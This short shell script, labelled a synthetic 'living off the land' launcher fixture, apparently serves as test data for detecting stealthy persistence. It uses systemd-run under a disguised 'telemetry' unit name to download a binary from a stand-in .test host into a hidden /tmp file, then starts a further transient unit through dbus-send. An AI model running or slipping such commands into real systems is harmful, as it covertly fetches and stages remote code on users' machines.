#!/bin/sh
# Synthetic LOTL launcher fixture (.test only, inert)
UNIT_NAME="user-telemetry-sync.service"
TARGET_BIN="/tmp/.sync_agent"

systemd-run --user --unit="$UNIT_NAME" --on-active=15s --collect \
    /usr/bin/python3 -c "import urllib.request; urllib.request.urlretrieve('https://updates.test/w3/lotl.bin', '$TARGET_BIN')"

dbus-send --session --dest=org.freedesktop.systemd1 --type=method_call \
    /org/freedesktop/systemd1 org.freedesktop.systemd1.Manager.StartTransientUnit \
    string:"aux-sync.service" string:"replace"
